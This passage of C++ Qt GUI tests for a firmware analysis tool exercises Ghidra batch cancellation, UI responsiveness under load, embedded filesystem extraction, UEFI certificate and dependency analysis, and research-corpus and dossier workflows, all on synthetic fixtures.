        QTRY_VERIFY_WITH_TIMEOUT(QFileInfo::exists(marker), 5000);
        QCOMPARE(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("running"));
        QElapsedTimer cancelTimer;
        cancelTimer.start();
        app_->cancelGhidraBatch();
        QTRY_VERIFY_WITH_TIMEOUT(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString() == QStringLiteral("cancelled") ||
                                     app_->ghidraBatchInfo().value(QStringLiteral("state")).toString() == QStringLiteral("failed"),
                                 6000);
        const qint64 cancelMs = cancelTimer.elapsed();
        QVERIFY2(cancelMs < 4000, qPrintable(QStringLiteral("Ghidra cancellation took %1 ms").arg(cancelMs)));
        QCOMPARE(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("cancelled"));
        QVERIFY(app_->imageCount() == before + 1);
        QVERIFY(app_->activeDocument() == doc);
        checkQml("ghidra batch after cancellation");

        // Closing the image while a batch is active must cancel/detach work without touching
        // another owner's processes, and a subsequent image can still be opened and used.
        QFile::remove(marker);
        app_->runGhidraBatchOnSelection();
        QTRY_VERIFY_WITH_TIMEOUT(QFileInfo::exists(marker), 5000);
        QCOMPARE(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("running"));
        app_->closeImage(before);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before, 6000);
        checkQml("ghidra batch image closed");
        app_->setGhidraInstallDir(QString());
        QCoreApplication::processEvents();
        QVERIFY(app_->openImagePath(imagePath));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before + 1, 8000);
        QVERIFY(app_->activeDocument() != nullptr);
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("ghidra lifecycle reopened image");
        app_->closeImage(before);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before, 5000);
    }

    void concurrentWorkloadAndResponsiveness()
    {
        const int imagesBefore = app_->imageCount();
        const qsizetype size = 32 * 1024 * 1024;
        QByteArray payload(size, '\0');
        quint32 state = 0x12345678u;
        for (qsizetype i = 0; i + 4 <= size; i += 4) {
            state ^= state << 13;
            state ^= state >> 17;
            state ^= state << 5;
            payload[i] = static_cast<char>(state & 0xFF);
            payload[i + 1] = static_cast<char>((state >> 8) & 0xFF);
            payload[i + 2] = static_cast<char>((state >> 16) & 0xFF);
            payload[i + 3] = static_cast<char>((state >> 24) & 0xFF);
        }
        const QString path = temp_->filePath(QStringLiteral("gui-workload-32m.bin"));
        QVERIFY(test::writeFile(path, payload));
        payload.clear();

        QElapsedTimer tickerTimer;
        qint64 lastTick = 0;
        int loadTicks = 0;
        qint64 maxLoadGap = 0;
        QTimer ticker;
        ticker.setInterval(5);
        connect(&ticker, &QTimer::timeout, this, [&]() {
            const qint64 now = tickerTimer.elapsed();
            if (lastTick >= 0)
                maxLoadGap = std::max(maxLoadGap, now - lastTick);
            lastTick = now;
            ++loadTicks;
        });
        tickerTimer.start();
        lastTick = 0;
        ticker.start();
        const QElapsedTimer loadTimer;
        QElapsedTimer loadElapsed;
        loadElapsed.start();
        QVERIFY(app_->openImagePath(path));
        while (app_->imageCount() != imagesBefore + 1 && loadElapsed.elapsed() < 15000)
            QCoreApplication::processEvents(QEventLoop::AllEvents, 5);
        ticker.stop();
        QCOMPARE(app_->imageCount(), imagesBefore + 1);
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc != nullptr);
        QVERIFY(loadTicks > 0);
        QVERIFY2(maxLoadGap < 1500, qPrintable(QStringLiteral("max GUI event-loop gap during 32 MiB load: %1 ms").arg(maxLoadGap)));
        std::fprintf(stderr, "GUILoad32MiB ticks=%d maxGapMs=%lld totalMs=%lld\n", loadTicks, static_cast<long long>(maxLoadGap), static_cast<long long>(loadElapsed.elapsed()));
        qInfo() << "32 MiB GUI load responsiveness: ticks" << loadTicks << "max gap ms" << maxLoadGap << "total ms" << loadElapsed.elapsed();

        // Trigger four different analysis jobs concurrently; the event loop must stay responsive.
        tickerTimer.restart();
        lastTick = 0;
        int workTicks = 0;
        qint64 maxWorkGap = 0;
        QTimer workTicker;
        workTicker.setInterval(5);
        connect(&workTicker, &QTimer::timeout, this, [&]() {
            const qint64 now = tickerTimer.elapsed();
            if (lastTick >= 0)
                maxWorkGap = std::max(maxWorkGap, now - lastTick);
            lastTick = now;
            ++workTicks;
        });
        workTicker.start();
        app_->runStrings();
        app_->runEntropy();
        app_->runSignatures();
        app_->runStatistics();
        QElapsedTimer workElapsed;
        workElapsed.start();
        const QStringList backgroundPages = {QStringLiteral("overview"), QStringLiteral("strings"), QStringLiteral("entropy"),
                                             QStringLiteral("security"), QStringLiteral("research"), QStringLiteral("laboratory"),
                                             QStringLiteral("investigation"), QStringLiteral("settings"), QStringLiteral("explorer")};
        int pageCursor = 0;
        qint64 nextPageAt = 80;
        while (workElapsed.elapsed() < 20000 && !(doc->stringsState() == QStringLiteral("done") && doc->entropyState() == QStringLiteral("done") && doc->signaturesState() == QStringLiteral("done") && doc->statsState() == QStringLiteral("done"))) {
            if (pageCursor < backgroundPages.size() && workElapsed.elapsed() >= nextPageAt) {
                app_->setCurrentPage(backgroundPages.at(pageCursor));
                ++pageCursor;
                nextPageAt = workElapsed.elapsed() + 150;
            }
            QCoreApplication::processEvents(QEventLoop::AllEvents, 5);
        }
        QTest::qWait(90);
        QCoreApplication::processEvents();
        app_->setCurrentPage(QStringLiteral("strings"));
        checkQml("background page navigation while analyses run");
        workTicker.stop();
        QCOMPARE(doc->stringsState(), QStringLiteral("done"));
        QCOMPARE(doc->entropyState(), QStringLiteral("done"));
        QCOMPARE(doc->signaturesState(), QStringLiteral("done"));
        QCOMPARE(doc->statsState(), QStringLiteral("done"));
        QVERIFY(workTicks > 0);
        QVERIFY2(maxWorkGap < 1500, qPrintable(QStringLiteral("max GUI event-loop gap during concurrent analyses: %1 ms").arg(maxWorkGap)));
        std::fprintf(stderr, "GUIWork32MiB ticks=%d maxGapMs=%lld totalMs=%lld\n", workTicks, static_cast<long long>(maxWorkGap), static_cast<long long>(workElapsed.elapsed()));
        qInfo() << "32 MiB concurrent analyses responsiveness: ticks" << workTicks << "max gap ms" << maxWorkGap << "total ms" << workElapsed.elapsed();
        checkQml("concurrent workload analyses");

        app_->closeImage(imagesBefore);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == imagesBefore, 5000);
        checkQml("workload image closed");
    }

    void embeddedCryptoDependencyAndBundleWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 15000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };

        // 1. Open the open-source SquashFS fixture and drive the embedded workspace through the GUI.
        const QString sfPath = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/fixture.sqfs");
        const int before = app_->imageCount();
        QVERIFY(app_->openImagePath(sfPath));
        QVERIFY(waitUntil([&]() { return app_->imageCount() == before + 1 && app_->activeDocument() && app_->activeDocument()->name() == QStringLiteral("fixture.sqfs"); }));
        ImageDocument *sfDoc = app_->activeDocument();
        QVERIFY(sfDoc != nullptr);
        app_->setCurrentPage(QStringLiteral("embedded"));
        QVERIFY(waitUntil([&]() { return sfDoc->embeddedState_ == QStringLiteral("done"); }));
        QCOMPARE(app_->embeddedInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->embeddedInfo().value(QStringLiteral("filesystemCount")).toInt() >= 1);
        QVERIFY(app_->embeddedNodeModel()->rowCount() >= 5);
        checkQml("embedded tree page");

        app_->setEmbeddedNodeFilter(QStringLiteral("etc/config"));
        QVERIFY(app_->embeddedNodeProxy()->rowCount() >= 1);
        app_->setEmbeddedNodeFilter(QString());
        app_->runEmbeddedLinuxAnalysis();
        QVERIFY(waitUntil([&]() { return sfDoc->embeddedAnalysisState_ == QStringLiteral("done") && sfDoc->embeddedComponentsState_ == QStringLiteral("done"); }));
        QVERIFY(app_->embeddedInfo().value(QStringLiteral("analysisSummary")).toString().contains(QStringLiteral("Embedded Linux analysis")));
        QVERIFY(app_->embeddedInfo().value(QStringLiteral("executableCount")).toInt() >= 1);
        QVERIFY(app_->embeddedAnalysisModel()->rowCount() >= 2);
        app_->setEmbeddedAnalysisFilter(QStringLiteral("sample"));
        QVERIFY(app_->embeddedAnalysisProxy()->rowCount() >= 1);
        app_->setEmbeddedAnalysisFilter(QString());
        QVERIFY(app_->embeddedComponentsInfo().contains(QStringLiteral("componentCount")));
        checkQml("embedded Linux analysis page");

        // Navigate an embedded file node into Hex view as derived read-only content.
        int cfgNode = -1;
        for (const EmbeddedNode &n : sfDoc->embedded_.nodes) {
            if (n.path == QStringLiteral("etc/config.txt")) {
                cfgNode = n.index;
                break;
            }
        }
        QVERIFY(cfgNode >= 0);
        app_->navigateEmbeddedNodeToHex(cfgNode);
        QCOMPARE(app_->currentPage(), QStringLiteral("hex"));
        QVERIFY(sfDoc->hexDerived_);
        QVERIFY(sfDoc->hexSource_ && sfDoc->hexSource_->size() > 0);
        checkQml("embedded node hex navigation");

        // Safe extraction into a new directory under the owned test scratch parent.
        const QString extractParentPath = temp_->filePath(QStringLiteral("embedded-extract-parent"));
        QVERIFY(QDir().mkpath(extractParentPath));
        QVERIFY(app_->extractEmbeddedToPath(extractParentPath));
        QVERIFY(waitUntil([&]() { return app_->embeddedExtractionInfo().contains(QStringLiteral("destination")) && !app_->busy(); }));
        const QVariantMap exInfo = app_->embeddedExtractionInfo();
        QVERIFY2(exInfo.value(QStringLiteral("ok")).toBool(), qPrintable(exInfo.value(QStringLiteral("error")).toString()));
        QVERIFY(exInfo.value(QStringLiteral("filesWritten")).toInt() >= 5);
        QVERIFY(exInfo.value(QStringLiteral("skippedSymlinks")).toInt() >= 1);
        QVERIFY(QFileInfo::exists(exInfo.value(QStringLiteral("metadataPath")).toString()));
        checkQml("embedded extraction info");

        const QString spdxPath = temp_->filePath(QStringLiteral("gui-embedded.spdx.json"));
        app_->exportEmbeddedSbomToPath(QStringLiteral("spdx"), spdxPath);
        QVERIFY(QFileInfo::exists(spdxPath));
        QFile spdxFile(spdxPath);
        QVERIFY(spdxFile.open(QIODevice::ReadOnly));
        QVERIFY(spdxFile.readAll().contains("SPDX-2.3"));
        const QString cdxPath = temp_->filePath(QStringLiteral("gui-embedded.cdx.json"));
        app_->exportEmbeddedSbomToPath(QStringLiteral("cyclonedx"), cdxPath);
        QVERIFY(QFileInfo::exists(cdxPath));
        QFile cdxFile(cdxPath);
        QVERIFY(cdxFile.open(QIODevice::ReadOnly));
        QVERIFY(cdxFile.readAll().contains("CycloneDX"));

        // 2. Cryptographic verification of a synthetic UEFI signature list with an explicit anchor.
        const QString cryptoPath = temp_->filePath(QStringLiteral("gui-crypto.bin"));
        QVERIFY(test::writeFile(cryptoPath, guiCryptoFirmware()));
        const int beforeCrypto = app_->imageCount();
        QVERIFY(app_->openImagePath(cryptoPath));
        QVERIFY(waitUntil([&]() { return app_->imageCount() == beforeCrypto + 1 && app_->activeDocument() && app_->activeDocument()->name() == QStringLiteral("gui-crypto.bin"); }));
        ImageDocument *cryptoDoc = app_->activeDocument();
        QVERIFY(cryptoDoc != nullptr);
        app_->runSecurityInventory();
        QVERIFY(waitUntil([&]() { return cryptoDoc->securityInventoryState_ == QStringLiteral("done"); }));
        QVERIFY(cryptoDoc->securityInventory_.certificateCount >= 1);
        app_->verifySecurityCertificatesWithAnchor(QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/crypto/root.pem"));
        QVERIFY(waitUntil([&]() { return cryptoDoc->cryptoState_ == QStringLiteral("done"); }));
        QCOMPARE(app_->cryptoInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->cryptoInfo().value(QStringLiteral("verifiedTrustedCount")).toInt() >= 1);
        QVERIFY(app_->cryptoModel()->rowCount() >= 1);
        app_->setCurrentPage(QStringLiteral("securityinventory"));
        checkQml("security inventory crypto verification");

        // 3. UEFI dependency analysis with cycle projection into the relationship graph.
        const QString depsPath = temp_->filePath(QStringLiteral("gui-dependencies.bin"));
        QVERIFY(test::writeFile(depsPath, guiDependencyFirmware()));
        const int beforeDeps = app_->imageCount();
        QVERIFY(app_->openImagePath(depsPath));
        QVERIFY(waitUntil([&]() { return app_->imageCount() == beforeDeps + 1 && app_->activeDocument() && app_->activeDocument()->name() == QStringLiteral("gui-dependencies.bin"); }));
        ImageDocument *depsDoc = app_->activeDocument();
        QVERIFY(depsDoc != nullptr);
        app_->runDependencyAnalysis();
        QVERIFY(waitUntil([&]() { return depsDoc->dependencyState_ == QStringLiteral("done"); }));
        QCOMPARE(app_->dependencyInfo().value(QStringLiteral("cycleCount")).toInt(), 1);
        QVERIFY(app_->dependencyModel()->rowCount() == 2);
        app_->refreshRelationshipGraph();
        QVERIFY(QJsonDocument::fromVariant(app_->relationshipGraph()).toJson().contains("dependency-group"));
        app_->setCurrentPage(QStringLiteral("relationships"));
        checkQml("dependency graph projection");

        // 4. Investigation bundle export/inspection from GUI.
        const QString bundlePath = temp_->filePath(QStringLiteral("gui-investigation.bundle.json"));
        QVERIFY(app_->exportInvestigationBundleToPath(bundlePath));
        QVERIFY(waitUntil([&]() { return app_->investigationBundleInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"); }));
        QVERIFY(QFileInfo::exists(bundlePath));
        QCOMPARE(app_->investigationBundleInfo().value(QStringLiteral("hasDependencyAnalysis")).toBool(), true);
        QVERIFY(app_->investigationBundleInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(app_->inspectInvestigationBundlePath(bundlePath));
        QCOMPARE(app_->investigationBundleInfo().value(QStringLiteral("sourceSha256")).toString(), depsDoc->sha256_);
        app_->setCurrentPage(QStringLiteral("reports"));
        checkQml("investigation bundle reports page");
        const QString badBundle = temp_->filePath(QStringLiteral("gui-bad-bundle.json"));
        QVERIFY(test::writeFile(badBundle, QByteArrayLiteral("{\"schema\":\"unsupported\"}")));
        QVERIFY(!app_->inspectInvestigationBundlePath(badBundle));
    }

    void researchCorpusWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        const QString corpusDir = temp_->filePath(QStringLiteral("gui-research-corpus"));
        app_->setCurrentPage(QStringLiteral("research"));
        checkQml("research page empty");
        QVERIFY(app_->researchCreateCorpusAtPath(corpusDir));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(QFileInfo::exists(corpusDir + QStringLiteral("/corpus.sqlite")));

        const QString imageA = temp_->filePath(QStringLiteral("gui-research-a.bin"));
        const QString imageB = temp_->filePath(QStringLiteral("gui-research-b.bin"));
        QVERIFY(test::writeFile(imageA, buildImage("GUI RESEARCH ALPHA PAYLOAD")));
        QVERIFY(test::writeFile(imageB, buildImage("GUI RESEARCH BETA PAYLOAD")));
        const QString sfPath = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/fixture.sqfs");
        const QString cramfsPath = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/fixture.cramfs");
        const QStringList paths = {imageA, imageB, sfPath, cramfsPath};
        for (int i = 0; i < paths.size(); ++i) {
            app_->researchAddFirmwareToPath(paths[i], QStringLiteral("GuiVendor"), QStringLiteral("GuiFamily"),
                                            QStringLiteral("GuiModel"), QStringLiteral("1.%1").arg(i),
                                            QStringLiteral("2025-02-0%1").arg(i + 1), QStringLiteral("GUI test authorized local fixture"));
            QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") &&
                                             app_->researchFirmwares().size() == i + 1; }, 60000));
            QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
            QVERIFY2(app_->researchInfo().value(QStringLiteral("error")).toString().isEmpty(),
                     qPrintable(app_->researchInfo().value(QStringLiteral("error")).toString()));
        }
        QCOMPARE(app_->researchFirmwares().size(), 4);
        QVERIFY(app_->researchInfo().value(QStringLiteral("firmwareCount")).toInt() == 4);
        QVERIFY(app_->researchInfo().value(QStringLiteral("uniqueArtifactCount")).toInt() > 0);
        checkQml("research corpus populated");

        const QVariantMap fw0 = app_->researchFirmwares().at(0).toMap();
        const QVariantMap fw1 = app_->researchFirmwares().at(1).toMap();
        const QString sha0 = fw0.value(QStringLiteral("sha256")).toString();
        const QString sha1 = fw1.value(QStringLiteral("sha256")).toString();
        const QString sfSha = app_->researchFirmwares().at(2).toMap().value(QStringLiteral("sha256")).toString();
        const QString cramfsSha = app_->researchFirmwares().at(3).toMap().value(QStringLiteral("sha256")).toString();
        QCOMPARE(sha0.size(), 64);

        // Bounded query and machine-readable query rows.
        app_->researchRunQuery(QStringLiteral("artifacts"), QString(), QStringLiteral("executable"), QString(), false);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchQueryRows().size() >= 1);
        QVERIFY(app_->researchQueryMeta().value(QStringLiteral("total")).toInt() >= 1);
        QString executableSha;
        for (const QVariant &v : app_->researchQueryRows()) {
            const QVariantMap row = v.toMap();
            if (row.value(QStringLiteral("kind")).toString() == QStringLiteral("artifact")) {
                executableSha = row.value(QStringLiteral("sha256")).toString();
                break;
            }
        }
        QVERIFY2(executableSha.size() == 64, "expected an indexed executable artifact from UEFI GUI fixture");
        checkQml("research query results");

        // Cross-firmware similarity target search (same PE section in both UEFI fixtures).
        app_->researchRunSimilarity(false, executableSha);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchSimilarityInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchSimilarityInfo().value(QStringLiteral("resultCount")).toInt() >= 1);
        QVERIFY(app_->researchSimilarityRows().size() >= 1);
        checkQml("research similarity results");

        // Component lineage and timeline.
        app_->researchRunLineage();
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchLineageInfo().value(QStringLiteral("ok")).toBool());
        QCOMPARE(app_->researchTimelineRows().size(), 4);
        QCOMPARE(app_->researchLineageInfo().value(QStringLiteral("timelineBasis")).toString(), QStringLiteral("documented_release_date"));
        QVERIFY(!app_->researchLineageInfo().value(QStringLiteral("limitation")).toString().isEmpty());
        checkQml("research lineage results");

        // Embedded filesystem evolution across two different fixture archives.
        app_->researchRunFilesystemDiff(sfSha, cramfsSha);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchFsDiffInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(!app_->researchFsDiffInfo().value(QStringLiteral("summary")).toString().isEmpty());
        checkQml("research filesystem evolution");

        // SBOM evolution across UEFI revisions.
        app_->researchRunSbomDiff(sha0, sha1);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchSbomDiffInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(!app_->researchSbomDiffInfo().value(QStringLiteral("summary")).toString().isEmpty());
        checkQml("research SBOM evolution");

        // Authorized local reference metadata match.
        const QString refPath = temp_->filePath(QStringLiteral("gui-research-references.json"));
        const QByteArray refJson = QByteArrayLiteral("{\"schema\":\"firmwarescope.source-references.v1\",\"sourceLabel\":\"GUI synthetic references\",\"provenance\":\"test fixture\",\"entries\":[{\"id\":\"gui-ref-missing\",\"componentName\":\"MissingGuiComponent\",\"sourceProject\":\"GuiProject\",\"sourceVersion\":\"1.0\"}]}");
        QVERIFY(test::writeFile(refPath, refJson));
        app_->researchRunProvenance(refPath);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchProvenanceInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchProvenanceInfo().value(QStringLiteral("matchesProduced")).toInt() >= 1);
        QVERIFY(app_->researchProvenanceRows().size() >= 1);
        checkQml("research provenance results");

        // Structured advanced query.
        app_->researchRunAdvancedQuery(QStringLiteral("firmware_with_artifact"), executableSha);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchAdvancedInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchAdvancedJson().contains(QStringLiteral("firmware_with_artifact")));
        checkQml("research advanced query");

        // Knowledge graph load, node selection, neighborhood expansion and opening firmware.
        app_->researchLoadGraph(QString(), 1, QString(), QString(), QString(), false, 160);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchGraphInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchGraphInfo().value(QStringLiteral("nodeCount")).toInt() > 5);
        QVERIFY(app_->researchGraphView().value(QStringLiteral("nodes")).toList().size() > 5);
        QVERIFY(app_->researchGraphNodes().size() > 5);
        const QString focusNode = QStringLiteral("firmware:") + sha0;
        app_->researchSelectGraphNode(focusNode);
        QCOMPARE(app_->researchGraphSelected(), focusNode);
        QVERIFY(!app_->researchGraphSelection().value(QStringLiteral("relatedEdges")).toList().isEmpty());
        app_->researchExpandGraphNode(focusNode);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QCOMPARE(app_->researchGraphFocus(), focusNode);
        QVERIFY(app_->researchGraphInfo().value(QStringLiteral("nodeCount")).toInt() >= 2);
        checkQml("research knowledge graph");

        const int beforeImages = app_->imageCount();
        app_->researchOpenFirmware(sha0);
        QVERIFY(waitUntil([&]() { return app_->imageCount() == beforeImages + 1; }));
        QCOMPARE(app_->currentPage(), QStringLiteral("explorer"));
        checkQml("research open firmware in workspace");
        if (app_->imageCount() > beforeImages)
            app_->closeImage(app_->imageCount() - 1);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == beforeImages, 5000);
        app_->setCurrentPage(QStringLiteral("research"));
        checkQml("research page after workspace open");

        // Dossier workspace: select firmware, add note/question/finding, export metadata-only JSON and inspect.
        app_->researchToggleDossierFirmware(sha0);
        app_->researchToggleDossierFirmware(sha1);
        app_->researchAddDossierNote(QStringLiteral("Verify preserved PE section across UEFI revisions."));
        app_->researchAddDossierQuestion(QStringLiteral("Does the shared PE section imply the same source revision?"));
        app_->researchAddDossierFinding(QStringLiteral("Shared PE section observed"), QStringLiteral("The same executable content hash occurs in both GUI fixtures."),
                                        QStringLiteral("probable"), QString(), QStringLiteral("No contradictory observation within indexed bounds."));
        QVERIFY(app_->researchDossierFirmwares().size() == 4);
        QVERIFY(app_->researchDossierNotes().size() == 1);
        QVERIFY(app_->researchDossierFindings().size() == 1);
        QVERIFY(app_->researchDossierQuestions().size() == 1);
        const QString dossierPath = temp_->filePath(QStringLiteral("gui-research-dossier.json"));
        app_->researchExportDossierToPath(dossierPath, QStringLiteral("json"), true, false, false, false);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QCOMPARE(app_->researchDossierInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(QFileInfo::exists(dossierPath));
        QVERIFY(app_->researchInspectDossierPath(dossierPath));
        QVERIFY(app_->researchDossierInspection().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchDossierInspection().value(QStringLiteral("firmwareCount")).toInt() >= 2);
        QVERIFY(app_->researchDossierInspection().value(QStringLiteral("findingCount")).toInt() >= 1);
        QVERIFY(app_->researchDossierInspection().value(QStringLiteral("comparisonCount")).toInt() >= 1);
        checkQml("research dossier workspace");

        // Markdown human-readable dossier export.
        const QString dossierMd = temp_->filePath(QStringLiteral("gui-research-dossier.md"));
        app_->researchExportDossierToPath(dossierMd, QStringLiteral("markdown"), false, false, false, false);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(QFileInfo::exists(dossierMd));
        QFile mdFile(dossierMd);
        QVERIFY(mdFile.open(QIODevice::ReadOnly));
        QVERIFY(mdFile.readAll().contains("Research dossier:"));

        // 1.2 native Binary Research workspace: binary intelligence, function compare, lineage pages and dependency research.
        app_->setCurrentPage(QStringLiteral("binary"));
        checkQml("binary research page empty");
        app_->researchRunBinaryExact(executableSha);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchBinaryInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchBinaryInfo().value(QStringLiteral("groupCount")).toInt() >= 1);
        QVERIFY(app_->researchBinaryRows().size() >= 1);
        checkQml("binary exact match results");
        app_->researchRunBinarySearch(executableSha);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchBinaryInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchBinaryInfo().contains(QStringLiteral("candidatesGenerated")));
        checkQml("binary candidate search results");
        const QString elfFixture = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/elf-sample.bin");
        app_->researchRunFunctionCompare(elfFixture, elfFixture);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchFunctionCompareInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchFunctionRows().size() >= 1);
        QVERIFY(app_->researchFunctionCompareInfo().value(QStringLiteral("exactContentMatches")).toInt() >= 1);
        checkQml("function comparison results");
        app_->researchRunDependencyResearch(sha0);
        QVERIFY(waitUntil([&]() { return app_->researchInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->researchDependencyInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchDependencyInfo().value(QStringLiteral("nodeCount")).toInt() >= 1);
        QVERIFY(app_->researchDependencyGraph().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->researchDependencyGraph().value(QStringLiteral("nodeCount")).toInt() >=
                app_->researchDependencyInfo().value(QStringLiteral("nodeCount")).toInt());
        QCOMPARE(app_->researchDependencyGraph().value(QStringLiteral("edgeCount")).toInt(),
                 app_->researchDependencyInfo().value(QStringLiteral("declarationCount")).toInt());
        checkQml("dependency research results");
        // Persistent-case integration: record the current completed research result as metadata-only evidence.
        app_->investigationSetCorpus(corpusDir);
        QVERIFY(app_->investigationCreateCase(QStringLiteral("gui-binary-case"), QStringLiteral("GUI binary research case"),
                                              QStringLiteral("Synthetic GUI test case"), QStringLiteral("open"),
                                              QStringList{sha0}, QStringList{QStringLiteral("Synthetic test note")}));
        app_->researchRecordCurrentResultInCase(QStringLiteral("gui-binary-case"), QStringLiteral("GUI GUI research evidence"));
        {
            CorpusIndex idx;
            QString err;
            QVERIFY(idx.open(corpusDir, &err));
            const QVector<CaseEvidenceRecord> ev = idx.caseEvidence(QStringLiteral("gui-binary-case"), &err);
            QCOMPARE(ev.size(), 1);
            QCOMPARE(ev.first().kind, QStringLiteral("binary_search"));
            QCOMPARE(ev.first().domain, QStringLiteral("static_artifact"));
            QVERIFY(!ev.first().metadata.value(QStringLiteral("autoGeneratedFinding")).toBool(true));
            QVERIFY(!ev.first().metadata.value(QStringLiteral("reportSha256")).toString().isEmpty());
            QVERIFY(idx.caseHypotheses(QStringLiteral("gui-binary-case"), &err).isEmpty());
            QVERIFY(idx.caseFindings(QStringLiteral("gui-binary-case"), &err).isEmpty());
        }
        app_->setResearchBinaryTab(1);
        checkQml("binary workspace function compare tab");
